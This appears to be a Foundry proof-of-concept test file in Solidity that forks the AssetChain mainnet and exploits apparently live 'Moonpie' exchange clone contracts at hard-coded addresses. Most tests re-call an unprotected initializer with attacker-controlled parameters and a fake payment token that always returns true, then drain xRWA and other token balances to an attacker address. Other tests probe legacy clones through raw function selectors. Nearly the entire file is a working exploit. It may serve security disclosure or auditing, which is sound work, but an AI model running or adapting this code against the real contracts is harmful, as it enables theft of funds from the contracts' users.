// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function label(address, string calldata) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
}
interface IMoonpieV2 {
    struct InitializeParams {
        address token; address paymentToken; address feeReceiver; uint256 tradeFee; uint256 maxSupply;
        uint256 raiseTarget; address initialBuyer; address oracle; uint256 initialPurchaseAmount;
        uint256 teamAllocationCost; uint256 teamAllocationPercentage; address uniswapV3Factory;
        address nonfungiblePositionManager; address owner;
    }
    function __initialize(InitializeParams calldata params) external;
}

contract FakePaymentToken {
    function transferFrom(address,address,uint256) external pure returns (bool){return true;}
    function transfer(address,uint256) external pure returns (bool){return true;}
    function approve(address,uint256) external pure returns (bool){return true;}
    function balanceOf(address) external pure returns (uint256){return 1;}
    function allowance(address,address) external pure returns (uint256){return type(uint256).max;}
}

contract MoonpieFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant XRWA = 0x02afe9989D86a0357fbb238579FE035dc17BcAB0;
    address constant ATTACKER = address(0xBEEF01);
    address constant V2_ORACLE = 0x67dFd90607711e98475e70f8B1B30A569d28D5Dc;
    address constant LEGACY_ORACLE = 0xD708c5B2f159Aceb05629243D0FC6baF5aDFE483;
    address constant UNI_V3_FACTORY = 0xa9d53862D01190e78dDAf924a8F497b4F8bb5163;
    address constant NFPM = 0x8804e26B04f52B0183ECE80b797d1c1079956E56;
    address constant V2_EX_1 = 0x752B21A8280c121f52089B92a5c026775722d08b;
    address constant V2_EX_2 = 0x95171D12D8271c67a2870F8d8ebf6EAD3Ab089fD;
    address constant LEGACY_EX = 0x160fEB9F4cEe730a69D09806b7bB79D8f4C75eB1;
    address constant LEGACY_TOK = 0x593554C18920492ee6A3E1dD129FfbFc21fd11A1;
    bytes4 constant LEGACY_INIT_SELECTOR = 0x4e1ed5b2;
    bytes4 constant LEGACY_BUY_SELECTOR = 0x3610724e;
    bytes4 constant LEGACY_QUOTE_SELECTOR = 0xac762957; // calculatePurchaseTokenOut(uint256)

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    event log_named_string(string key, string val);

    function setUp() public {
        vm.createSelectFork("https://mainnet-rpc.assetchain.org", 2263857);
    }

    function test_live_pin_state() public {
        require(block.number == 2263857, "wrong block");
        emit log_named_uint("v2_ex1_xrwa", IERC20(XRWA).balanceOf(V2_EX_1));
        emit log_named_uint("v2_ex2_xrwa", IERC20(XRWA).balanceOf(V2_EX_2));
        emit log_named_uint("legacy_ex_xrwa", IERC20(XRWA).balanceOf(LEGACY_EX));
        emit log_named_uint("legacy_ex_token", IERC20(LEGACY_TOK).balanceOf(LEGACY_EX));
        emit log_named_uint("legacy_tok_supply", IERC20(LEGACY_TOK).totalSupply());
        emit log_named_uint("v2_ex1_tok", IERC20(0x706e8A4ba6D72C5bdcE659576f2C6F61ADD697cc).balanceOf(V2_EX_1));
    }

    function test_v2_reinit_two_clones_fresh() public {
        FakePaymentToken fake = new FakePaymentToken();
        address[2] memory exs = [V2_EX_1, V2_EX_2];
        uint256 gasStart = gasleft();
        for (uint i=0;i<2;i++){
            uint256 bal = IERC20(XRWA).balanceOf(exs[i]);
            require(bal>0,"bal0");
            uint256 beforeAtt = IERC20(XRWA).balanceOf(ATTACKER);
            IMoonpieV2.InitializeParams memory p = IMoonpieV2.InitializeParams({
                token: XRWA, paymentToken: address(fake), feeReceiver: ATTACKER, tradeFee: 0,
                maxSupply: bal, raiseTarget: 1, initialBuyer: ATTACKER, oracle: V2_ORACLE,
                initialPurchaseAmount: 0, teamAllocationCost: 1, teamAllocationPercentage: 100,
                uniswapV3Factory: UNI_V3_FACTORY, nonfungiblePositionManager: NFPM, owner: ATTACKER
            });
            vm.startPrank(ATTACKER);
            IMoonpieV2(exs[i]).__initialize(p);
            vm.stopPrank();
            require(IERC20(XRWA).balanceOf(exs[i]) == 0, "not drained");
            require(IERC20(XRWA).balanceOf(ATTACKER) == beforeAtt + bal, "no receipt");
            emit log_named_uint("drained_clone", uint256(uint160(exs[i])));
            emit log_named_uint("drained_amount", bal);
        }
        emit log_named_uint("total_drained_xrwa", IERC20(XRWA).balanceOf(ATTACKER));
        emit log_named_uint("gas_used_total", gasStart - gasleft());
    }

    function test_legacy_xrwa_probe() public {
        // Try re-initialising a legacy clone with token=xRWA and draining its sub-1-token xRWA balance.
        FakePaymentToken fake = new FakePaymentToken();
        uint256 bal = IERC20(XRWA).balanceOf(LEGACY_EX);
        require(bal > 0, "no xrwa");
        emit log_named_uint("legacy_xrwa_before", bal);
        bytes memory initCalldata = abi.encodeWithSelector(
            LEGACY_INIT_SELECTOR,
            XRWA, address(fake), ATTACKER, uint256(0), uint256(1e27),
            uint256(1606938044258990275541962092341162602522202993782792835301376),
            ATTACKER, LEGACY_ORACLE, uint256(0)
        );
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = LEGACY_EX.call(initCalldata);
        emit log_named_uint("legacy_init_ok", ok ? 1 : 0);
        if (!ok) { emit log_named_string("legacy_init_ret", string(ret)); return; }
        // read quote for 1e18 payment
        (bool okq, bytes memory q) = LEGACY_EX.staticcall(abi.encodeWithSelector(LEGACY_QUOTE_SELECTOR, uint256(1e18)));
        emit log_named_uint("quote_ok", okq ? 1 : 0);
        if (okq && q.length >= 32) {
            uint256 outPer = abi.decode(q,(uint256));
            emit log_named_uint("quote_out_per_1e18_payment", outPer);
            // attempt to buy a target of bal (0.9824262 tokens)
            uint256 target = bal;
            uint256 paymentAmount = outPer > 0 ? (target * 1e18) / outPer : 1e18;
            emit log_named_uint("paymentAmount_try", paymentAmount);
            vm.prank(ATTACKER);
            (bool ok2, bytes memory ret2) = LEGACY_EX.call(abi.encodeWithSelector(LEGACY_BUY_SELECTOR, paymentAmount));
            emit log_named_uint("legacy_buy_ok", ok2 ? 1 : 0);
            if (!ok2) emit log_named_string("legacy_buy_ret", string(ret2));
            emit log_named_uint("attacker_xrwa_gained", IERC20(XRWA).balanceOf(ATTACKER));
            emit log_named_uint("legacy_xrwa_after", IERC20(XRWA).balanceOf(LEGACY_EX));
            // try buying with a larger payment so output is >= 1e18
            vm.prank(ATTACKER);
            (bool ok3, bytes memory ret3) = LEGACY_EX.call(abi.encodeWithSelector(LEGACY_BUY_SELECTOR, uint256(1e27)));
            emit log_named_uint("legacy_buy_big_ok", ok3 ? 1 : 0);
            if (!ok3) emit log_named_string("legacy_buy_big_ret", string(ret3));
            emit log_named_uint("attacker_xrwa_gained2", IERC20(XRWA).balanceOf(ATTACKER));
            emit log_named_uint("legacy_xrwa_after2", IERC20(XRWA).balanceOf(LEGACY_EX));
        }
    }

    function test_legacy_init_with_initial_purchase_probe() public {
        FakePaymentToken fake = new FakePaymentToken();
        uint256 bal = IERC20(XRWA).balanceOf(LEGACY_EX);
        bytes memory initCalldata = abi.encodeWithSelector(
            LEGACY_INIT_SELECTOR,
            XRWA, address(fake), ATTACKER, uint256(0), uint256(1e27),
            uint256(1606938044258990275541962092341162602522202993782792835301376),
            ATTACKER, LEGACY_ORACLE, uint256(1e18)
        );
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = LEGACY_EX.call(initCalldata);
        emit log_named_uint("init_with_purchase_ok", ok ? 1 : 0);
        if (!ok) emit log_named_string("init_with_purchase_ret", string(ret));
        emit log_named_uint("attacker_xrwa_after_init", IERC20(XRWA).balanceOf(ATTACKER));
        emit log_named_uint("legacy_xrwa_after_init", IERC20(XRWA).balanceOf(LEGACY_EX));
        emit log_named_uint("bal_before", bal);
    }

    function test_legacy_buy_original_fresh() public {
        FakePaymentToken fake = new FakePaymentToken();
        address token = LEGACY_TOK;
        uint256 tokBal = IERC20(token).balanceOf(LEGACY_EX);
        uint256 beforeAtt = IERC20(token).balanceOf(ATTACKER);
        bytes memory initCalldata = abi.encodeWithSelector(
            LEGACY_INIT_SELECTOR,
            token, address(fake), ATTACKER, uint256(0), uint256(1e27),
            uint256(1606938044258990275541962092341162602522202993782792835301376),
            ATTACKER, LEGACY_ORACLE, uint256(0)
        );
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = LEGACY_EX.call(initCalldata);
        if (!ok) { assembly { revert(add(ret,32), mload(ret)) } }
        (bool okq, bytes memory q) = LEGACY_EX.staticcall(abi.encodeWithSelector(LEGACY_QUOTE_SELECTOR, uint256(1e18)));
        require(okq && q.length>=32, "quote");
        uint256 outPer = abi.decode(q,(uint256));
        emit log_named_uint("quote_outPer", outPer);
        uint256 target = uint256(1e21);
        uint256 paymentAmount = (target * 1e18) / outPer + 1e15;
        vm.prank(ATTACKER);
        (bool ok2, bytes memory ret2) = LEGACY_EX.call(abi.encodeWithSelector(LEGACY_BUY_SELECTOR, paymentAmount));
        if (!ok2) { assembly { revert(add(ret2,32), mload(ret2)) } }
        uint256 gained = IERC20(token).balanceOf(ATTACKER) - beforeAtt;
        emit log_named_uint("legacy_original_gained", gained);
        emit log_named_uint("legacy_original_before", tokBal);
        require(gained >= 1e18, "no whole tokens");
    }

    function test_legacy_xrwa_probe2() public {
        FakePaymentToken fake = new FakePaymentToken();
        uint256 bal = IERC20(XRWA).balanceOf(LEGACY_EX);
        bytes memory initCalldata = abi.encodeWithSelector(
            LEGACY_INIT_SELECTOR,
            XRWA, address(fake), ATTACKER, uint256(0), uint256(1e27),
            uint256(1606938044258990275541962092341162602522202993782792835301376),
            ATTACKER, LEGACY_ORACLE, uint256(0)
        );
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = LEGACY_EX.call(initCalldata);
        require(ok, string(ret));
        (bool okq, bytes memory q) = LEGACY_EX.staticcall(abi.encodeWithSelector(LEGACY_QUOTE_SELECTOR, uint256(1e18)));
        require(okq && q.length>=32, "quote");
        uint256 outPer = abi.decode(q,(uint256));
        // target 90% of balance, payment = target*1e18/outPer
        uint256 target = bal * 9 / 10;
        uint256 paymentAmount = (target * 1e18) / outPer;
        emit log_named_uint("target", target);
        emit log_named_uint("paymentAmount", paymentAmount);
        (bool okq2, bytes memory q2) = LEGACY_EX.staticcall(abi.encodeWithSelector(LEGACY_QUOTE_SELECTOR, paymentAmount));
        if (okq2 && q2.length>=32) emit log_named_uint("quote_for_payment", abi.decode(q2,(uint256)));
        vm.prank(ATTACKER);
        (bool ok2, bytes memory ret2) = LEGACY_EX.call(abi.encodeWithSelector(LEGACY_BUY_SELECTOR, paymentAmount));
        emit log_named_uint("buy_ok", ok2 ? 1 : 0);
        if (!ok2) emit log_named_string("buy_ret", string(ret2));
        emit log_named_uint("attacker_xrwa_gained", IERC20(XRWA).balanceOf(ATTACKER));
        emit log_named_uint("legacy_xrwa_after", IERC20(XRWA).balanceOf(LEGACY_EX));
        // Try payment for exactly full balance minus 1
        uint256 paymentFull = ((bal-1) * 1e18) / outPer;
        vm.prank(ATTACKER);
        (bool ok3, bytes memory ret3) = LEGACY_EX.call(abi.encodeWithSelector(LEGACY_BUY_SELECTOR, paymentFull));
        emit log_named_uint("buy_full_ok", ok3 ? 1 : 0);
        if (!ok3) emit log_named_string("buy_full_ret", string(ret3));
        emit log_named_uint("attacker_xrwa_gained2", IERC20(XRWA).balanceOf(ATTACKER));
        emit log_named_uint("legacy_xrwa_after2", IERC20(XRWA).balanceOf(LEGACY_EX));
    }

    function test_legacy_xrwa_topup_unlock() public {
        FakePaymentToken fake = new FakePaymentToken();
        uint256 bal = IERC20(XRWA).balanceOf(LEGACY_EX);
        require(bal < 1e18, "expected <1 token");
        // impersonate xRWA/USDT pool to fund attacker with top-up working capital (fork only model)
        address POOL = 0xD3133BC015E20DDbeF61205e8Cf1A577f966AB15;
        vm.prank(POOL);
        IERC20(XRWA).transfer(ATTACKER, 2e18);
        uint256 topup = uint256(1e18) - bal;
        vm.startPrank(ATTACKER);
        IERC20(XRWA).transfer(LEGACY_EX, topup);
        vm.stopPrank();
        require(IERC20(XRWA).balanceOf(LEGACY_EX) == 1e18, "topup failed");
        bytes memory initCalldata = abi.encodeWithSelector(
            LEGACY_INIT_SELECTOR,
            XRWA, address(fake), ATTACKER, uint256(0), uint256(1e27),
            uint256(1606938044258990275541962092341162602522202993782792835301376),
            ATTACKER, LEGACY_ORACLE, uint256(0)
        );
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = LEGACY_EX.call(initCalldata);
        require(ok, string(ret));
        (bool okq, bytes memory q) = LEGACY_EX.staticcall(abi.encodeWithSelector(LEGACY_QUOTE_SELECTOR, uint256(1e18)));
        require(okq, "quote");
        uint256 outPer = abi.decode(q,(uint256));
        emit log_named_uint("outPer_1e18_payment", outPer);
        // find payment to get at least 1e18 out. quote appears linear in whole tokens.
        uint256 payment = (uint256(1e18) * 1e18) / outPer + 1;
        emit log_named_uint("payment", payment);
        (bool okq2, bytes memory q2) = LEGACY_EX.staticcall(abi.encodeWithSelector(LEGACY_QUOTE_SELECTOR, payment));
        if (okq2 && q2.length >= 32) emit log_named_uint("quote_for_payment", abi.decode(q2,(uint256)));
        vm.prank(ATTACKER);
        (bool ok2, bytes memory ret2) = LEGACY_EX.call(abi.encodeWithSelector(LEGACY_BUY_SELECTOR, payment));
        emit log_named_uint("buy_ok", ok2 ? 1 : 0);
        if (!ok2) emit log_named_string("buy_ret", string(ret2));
        emit log_named_uint("attacker_xrwa_after", IERC20(XRWA).balanceOf(ATTACKER));
        emit log_named_uint("legacy_xrwa_after", IERC20(XRWA).balanceOf(LEGACY_EX));
        require(ok2, "unlock buy failed");
        require(IERC20(XRWA).balanceOf(ATTACKER) == 2e18 + 1e18 - topup, "net gain mismatch");
    }
}
